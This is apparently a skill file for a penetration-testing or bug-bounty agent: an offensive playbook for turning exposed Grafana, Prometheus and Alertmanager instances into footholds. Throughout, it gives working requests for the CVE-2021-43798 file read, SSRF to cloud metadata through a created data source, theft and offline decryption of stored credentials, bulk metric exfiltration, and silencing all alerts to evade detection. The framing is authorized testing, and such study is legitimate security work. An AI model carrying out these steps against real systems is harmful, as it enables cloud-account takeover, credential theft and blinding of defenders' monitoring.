---
name: grafana_prometheus
description: Attacking Grafana, Prometheus, Alertmanager, and exporter endpoints — converting an exposed observability stack into SSRF, stolen credentials, RCE, and lateral movement inside the internal network
triggers: "grafana, prometheus, /api/v1/query"
---

# Observability Stack: Grafana & Prometheus

An observability stack (Grafana, Prometheus, Alertmanager, Loki/Tempo/Jaeger,
exporters) is one of the best pivots available on an internal network. Year after
year these systems stay reachable: Shodan counts 300k+ Grafana instances exposed
to the internet, often with weak or missing auth. Each one holds plaintext
credentials for the backends it polls, and each sits where internal services and
cloud metadata are visible.

A reachable observability endpoint is the **way in**, never the finding. Once
"monitoring is exposed" closed a report; now it opens one. Recover the data source
credentials, push SSRF at internal ranges, lift cloud keys, get RCE, and take the
host or the cluster.

## Where to Attack

**Grafana** (default `:3000`)
- The browser UI and its REST API (`/api/*`), login flow, org and user administration, snapshots
- Data sources: one per backend, each holding connection details and login material (Prometheus, Loki, Tempo, MySQL/Postgres, Elasticsearch, InfluxDB, CloudWatch, Azure Monitor, and more)
- The data source **proxy** (`/api/datasources/proxy/...`, `/api/ds/query`). Requests leave from the server, so you have an SSRF primitive
- Plugins (Image Renderer and Infinity among them), which add SSRF/RCE surface
- Alerting → contact points and webhook receivers, which call outbound URLs (another SSRF vector)

**Prometheus** (default `:9090`)
- Query API (`/api/v1/query`, `/graph`), config/targets/status endpoints, federation, and an admin/lifecycle API

**Alertmanager** (default `:9093`)
- Alert and silence API (`/api/v2/*`); receiver credentials sit in the config file

**Alongside the big three**: node_exporter (`:9100`), Loki (`:3100`), cAdvisor/kubelet (`:4194`/`:10250`), kube-state-metrics (`:8080`), Pushgateway (`:9091`), Tempo, Jaeger UI (`:16686`), Thanos/Cortex/Mimir/VictoriaMetrics

## Recon

**Fingerprint the version** (the version decides which CVEs apply)
```
GET /api/health                     # Grafana: {"version":"...","commit":"..."}
GET /api/frontend/settings          # buildInfo, enabled auth, datasource types
GET /login                          # Grafana login page / footer version
GET /api/v1/status/buildinfo        # Prometheus version
GET /metrics                        # any exporter → prometheus/node/go_* series
```

**Check auth posture: try unauthenticated access first, always**
```
GET /api/datasources                # Grafana: 200 = anon/viewer has admin-ish read
GET /?orgId=1                        # anonymous access enabled? lands on dashboards
GET /api/v1/targets                  # Prometheus: 200 = no auth
GET /api/v2/status                   # Alertmanager: 200 = no auth
```

**Places credentials leak in**
- Grafana ships `admin:admin`, the first-login prompt offers a **Skip** button, and about one internet-facing instance in five still answers to the default
- Guest and viewer roles, open sign-up, anonymous org access (`auth.anonymous`)
- API keys or service account tokens left in JS bundles, git, or CI logs (`Authorization: Bearer glsa_...` / `eyJ...`)

## Vulnerability Highlights and CVEs

### CVE-2021-43798: unauthenticated path traversal in Grafana

Affected builds run from 8.0.0-beta1 through 8.3.0. The plugin static route
resolves traversal sequences, so any file the process can reach comes back, and
**no authentication is involved**. Every install ships pre-installed plugins, so
the route is always there.
```
curl --path-as-is 'http://host:3000/public/plugins/mysql/../../../../../../../../etc/passwd'
# other plugin ids that always exist: prometheus, graph, text, alertlist, table-old
```
Files worth pulling:
- `/etc/grafana/grafana.ini` and `conf/defaults.ini` → `secret_key`, SMTP/LDAP credentials, and the admin password
- `/var/lib/grafana/grafana.db` (SQLite) → `data_source.secure_json_data`, AES-encrypted under `secret_key` (decrypt offline for backend passwords and tokens), plus session tokens and API key hashes
- `/proc/self/environ`, cloud credential files (`~/.aws/credentials`), and the service account token Kubernetes mounts at `/var/run/secrets/kubernetes.io/serviceaccount/token`)

### CVE-2024-9264: SQL Expressions, RCE and LFI through DuckDB

Affected range: **v11.0.0–11.2.x** (10.x is clear). This experimental feature
passes user input into the `duckdb` CLI with insufficient sanitization, giving
command injection and arbitrary file read. A feature-flag bug leaves it enabled
for the API, but exploitation requires **the `duckdb` binary on Grafana's `$PATH`**
(nothing ships it by default). Any account at **Viewer or above** can trigger
it. CVSS 9.4.
- Probe: establish first whether `duckdb` is installed, then exercise the SQL Expressions query path. File reads come through `read_csv`/`read_blob`-style functions; command execution through DuckDB's shell and its `install`/`load` extension mechanics.
- The mitigation you will usually meet: `duckdb` removed from PATH.

### CVE-2025-4123: open redirect and stored XSS, chained to SSRF

Double-encoded traversal (`..%2f`) in the client path, combined with `/redirect`,
sends the victim to an attacker origin that serves a malicious plugin manifest.
The resulting JS executes in the trusted grafana origin, which is stored XSS.
Where the **Image Renderer** plugin is installed, the chain extends to full-read
SSRF:
```
POST /api/render?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```
Anonymous access enabled (common on demo and lab installs) removes the need for
credentials entirely.

### CVE-2021-39226 / CVE-2024-1313: snapshot auth bypass

An unauthenticated viewer reaches the lowest-key snapshot through
`/api/snapshots/:key` and `/dashboard/snapshot/:key`, and where `public_mode` is
set can delete it too. CVE-2024-1313 lets a user in a *different org* delete
snapshots by view key. Walk the snapshot IDs to collect dashboard data and query
values that leaked into it.

### Prometheus / Alertmanager: exposure is the vulnerability

Neither ships with **authentication**, and both projects document the risk of
exposing them. A CVE is rarely the point; reachability is. The payout is recon,
leaked credentials, and pivoting, covered next.

## Pivoting: From Observability to Real Compromise

This is the part that matters. Convert each exposure into something consequential,
and describe the pivot in the finding instead of merely naming the open endpoint.

### 1. Full-read SSRF through the Grafana data-source proxy (internal network plus cloud metadata)
Grafana OSS validates data source URLs with a **no-op validator** and ships an
**empty `data_source_proxy_whitelist`**, and empty permits anything. The proxy
resolves the requested path against the **base URL stored on the selected data
source**, so an arbitrary target requires first creating (or editing) a data
source pointed at the internal or metadata host. That needs data-source write
permission (Editor/Admin, or a role holding `datasources:create`/`:write`).

Watch the id you relay through. An ordinary Prometheus data source id aimed at a
metadata path sends the request to Prometheus, not to the metadata service: that
is not SSRF, and filing it as such is wrong. Once a data source points at the
target host, Grafana issues the request server-side and returns the **entire
response body**.
```
# Step 1: create/edit a data source with an attacker-chosen base URL, e.g.
POST /api/datasources  {"name":"x","type":"prometheus","access":"proxy",
                        "url":"http://169.254.169.254"}       # returns the new <id>
# Step 2: relay through THAT data source's id (path appended to its base URL):
GET /api/datasources/proxy/<id>/latest/meta-data/iam/security-credentials/<role>   # AWS IMDSv1
# GCP: base url http://metadata.google.internal + header Metadata-Flavor: Google
#      → /computeMetadata/v1/instance/service-accounts/default/token
# Internal APIs, k8s API server, admin panels, other cloud services (one DS per host)
```
What lands: metadata credentials open the cloud account, internal API reads return
data, and the network map names the next target. Test the **alerting
contact-point/webhook** (an outbound URL you control) and plugin SSRFs (Infinity's
CVE-2025-8341, for instance) as vectors in their own right.

The **Image Renderer** also produces SSRF, without any arbitrary-URL proxy: it
renders Grafana dashboard and panel routes (`/render/d-solo/...`). SSRF appears
when a render request can be coerced into fetching an internal URL, for example
chained with CVE-2025-4123, never from a `?url=` parameter.

### 2. Grafana admin rights → a credential from every backend
Any session works, whether it came from default creds, anon-admin, a leaked token,
or a CVE-2021-43798 read:
```
GET /api/datasources          # host, port, db, user for 5–15 backends
GET /api/admin/settings        # SMTP, LDAP bind, OAuth secrets, DB DSN (grafana.ini runtime)
```
`secureJsonData` holds backend passwords and tokens encrypted, and the API will
not return them. Two routes remain: (a) drive the data source proxy so Grafana
**queries the backend on your behalf**, no plaintext needed, or (b) decrypt
`grafana.db`'s `secure_json_data` offline with the `secret_key` you took from
grafana.ini. Whichever credential falls out (Postgres, MySQL, Elasticsearch,
CloudWatch or Azure keys) opens its own system.

### 3. Prometheus configuration and target lists → scraped credentials and an inventory
```
GET /api/v1/status/config      # loaded prometheus.yml
GET /api/v1/targets            # every scrape target + discovery metadata labels
```
Fields typed as secret (`basic_auth.password`, `authorization.credentials`, bearer
tokens, OAuth client secrets, `remote_write`/`remote_read` among them) render as
`<secret>`, so **do not** report those as leaked unless a real value appears.
What does leak: **usernames** (`basic_auth.username`), and worse, **credentials
inside target/endpoint URLs** (`https://user:pass@host/...`), which are never
masked. Even redacted, `remote_write`/`remote_read` blocks disclose internal
backend endpoints (Grafana Cloud/Cortex/Mimir/Thanos hosts) and their usernames.
Internal DNS comes through `kubernetes_sd_configs` and cloud service discovery,
whose URL fields can also carry credentials.

Combine target lists with `__meta_*` and `__address__` labels and you have a free
map of the internal network: hostnames, ports, k8s namespaces, cloud instance IDs.

### 4. PromQL and metrics → topology, versions, and known-CVE targeting
Metrics are a recon goldmine. Query without auth:
```
GET /api/v1/query?query=up                          # every monitored service (host:port)
GET /api/v1/query?query=node_uname_info             # kernel/OS/host
GET /api/v1/query?query=node_dmi_info               # cloud provider / hardware
GET /api/v1/query?query=node_network_info           # interfaces, internal IPs/MACs
GET /api/v1/query?query=kube_pod_info               # pods, namespaces, node IPs (KSM)
GET /api/v1/query?query=kube_node_info              # node hostnames, kubelet/kubeproxy versions
GET /api/v1/query?query={__name__=~"..._build_info"} # exact component versions
GET /api/v1/label/__name__/values                   # enumerate all metric names → app inventory
GET /federate?match[]={__name__=~".%2b"}             # bulk-exfil series via federation
```
Match exact versions (`*_build_info`, `kube_node_info`) against CVEs and the
vulnerable components become targets. `up` and `kube_pod_info` list internal
services that never appear from outside. cAdvisor/kubelet and kube-state-metrics
add container images, args, and labels (sometimes with secrets in env-derived
labels), plus the full cluster layout.

### 5. Alertmanager → stolen credentials, SSRF, and silenced alerts (anti-forensics)
```
GET /api/v2/status             # config (receiver creds often masked, structure/routes leak)
POST /api/v2/silences          # unauth in default deploys → silence ALL alerts
```
- `alertmanager.yml` keeps **plaintext** Slack webhook URLs, PagerDuty routing keys, SMTP passwords, and OpsGenie/VictorOps keys. Read them through a file read (CVE-2021-43798 style) or config access, then reuse them to spoof alerts or manipulate the on-call rotation.
- Webhook receivers are SSRF too: where the receiver URL is influenceable, aim it at internal endpoints.
- Silence abuse: one `POST /api/v2/silences` with the matcher `alertname=~".+"` for 30d mutes security and ops alerting for the whole window you operate in. That is **detection-evasion** impact; record it as such.

### 6. Log and trace backends (Loki, Tempo, Jaeger) → secrets in transit
Loki (`/loki/api/v1/query_range`), Tempo, and the Jaeger UI (`:16686`) routinely
hold **request bodies, headers, tokens, session cookies, SQL, and stack traces**
captured from live traffic. Search them for `authorization`, `password`, `token`,
`set-cookie`, and PII. One bearer token or session cookie found in a log is an
account or service takeover.

## Method

1. **Discover**: find which stack services answer (`:3000/:9090/:9093/:9100/:3100/:16686`, `/metrics`, `/api/health`).
2. **Fingerprint versions**, then narrow to the CVEs that fit (43798, 9264, 4123, 39226/1313, Infinity 8341).
3. **Walk the auth matrix**: unauth, anon, viewer, default creds, leaked token, component by component.
4. **Recon pivot**: gather Prometheus config and targets plus a PromQL inventory, and list Grafana `/api/datasources`.
5. **SSRF pivot**: aim data source proxy, render, or webhook requests at internal services and `169.254.169.254`.
6. **Credential pivot**: a file read (43798) yields `secret_key`, which unlocks `grafana.db`; scrape, remote_write, and receiver creds then take you into each backend in turn.
7. **Deepen**: RCE where `duckdb` exists (9264), the cloud account through metadata, a k8s SA token, database access. Show the impact that actually lands.

## Validation

- SSRF: bring back the **full body** of an internal-only URL (metadata credentials, internal API JSON) through Grafana. Timing or blind signals prove nothing.
- Credential theft: hand over the leaked secret AND demonstrate it working (a backend or cloud login), or state plainly how it would be reused.
- File read (43798): dump `/etc/passwd` or `grafana.ini` with `--path-as-is`, and name the affected version.
- RCE (9264): confirm `duckdb` is on PATH, then show command execution or a file read, noting version 11.x.
- Recon: for Prometheus/Alertmanager exposure, attach the sensitive data actually recovered (leaked creds, internal inventory) to the open endpoint, so the finding demonstrates impact rather than reachability.

## False Positives / Down-rate

- Reachable only from localhost, or from the same trusted segment by design, or behind an authenticating reverse proxy. Test through the real ingress.
- Grafana Enterprise validates URLs properly, and OSS with `data_source_proxy_whitelist` set → SSRF goes nowhere.
- CVE-2024-9264 with **`duckdb` absent from PATH** → nothing to exploit, no RCE finding.
- Versions carrying the fix (Grafana at or above the fixed release per CVE; confirm via `/api/health`).
- **Demo/sandbox instances holding synthetic data**: down-rate per demo-data guidance; monitoring on a throwaway target earns scant credit.
- Metrics that are public and non-sensitive by design, such as a deliberately public status page.

## Impact

- Cloud account takeover through metadata credentials collected via SSRF, read access into the internal network, and a working map of it.
- Any credential Grafana/Prometheus/Alertmanager holds for a backend, stolen → lateral movement into databases, Elasticsearch, cloud APIs.
- Code execution on the Grafana box (CVE-2024-9264), alongside arbitrary file reads (CVE-2021-43798).
- Kubernetes recon → exposed SA token or kubelet → the cluster is lost.
- Alert suppression buying detection evasion; secrets and PII surfacing in logs and traces.

## Practical Pointers

1. Fingerprint the version first (`/api/health`, `/api/v1/status/buildinfo`); it tells you whether you face RCE, file read, or recon.
2. An exposed dashboard is never the finding; the pivot is. Reach metadata credentials, backend credentials, or RCE before writing it up.
3. `<secret>` masking in Prometheus leaves gaps: hunt usernames and **URL-embedded credentials** across `/api/v1/status/config` and `remote_write`.
4. Plaintext passwords are not required for data to leave: through the data source proxy, Grafana queries its own backends for you.
5. Exact component versions arrive via `*_build_info` and `kube_node_info`. Turn them into CVE targets immediately.
6. The `ssrf`, `information_disclosure`, `kubernetes`, `aws`/`gcp`, and `authentication_jwt` skills pair well here; for quick triage, `nuclei` templates (`grafana-*`, `prometheus-*`).
7. On k8s, an exposed Prometheus or KSM often maps the cluster and every image version with zero auth. That is a recon multiplier, so start there.

## Summary

Treat Grafana and Prometheus as pivot engines rather than endpoints. Grafana
stores recoverable credentials for every backend, proxies arbitrary server-side
requests by default (SSRF → cloud metadata), reads arbitrary files
(CVE-2021-43798), and reaches RCE (CVE-2024-9264). Prometheus and Alertmanager
give up inventory, versions, and scrape or receiver credentials with no
authentication in the way. Each reachable observability service is therefore a
doorway into the internal network, the cloud account, databases, and the cluster.
Prove the journey.
